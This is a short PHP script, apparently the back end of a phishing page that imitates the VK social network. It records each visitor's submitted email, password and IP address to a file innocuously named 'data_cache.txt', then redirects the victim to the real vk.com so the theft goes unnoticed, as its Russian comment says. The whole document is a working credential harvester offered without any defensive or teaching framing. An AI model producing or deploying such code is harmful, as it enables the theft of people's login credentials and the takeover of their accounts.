<?php
$log_file = "data_cache.txt";
$data = date("Y-m-d H:i:s") . " | IP: " . $_SERVER['REMOTE_ADDR'] . " | Login: " . $_POST['email'] . " | Pass: " . $_POST['pass'] . "\n";
file_put_contents($log_file, $data, FILE_APPEND);

// Немедленное перенаправление на реальный ВК
header("Location: https://vk.com");
exit();
?>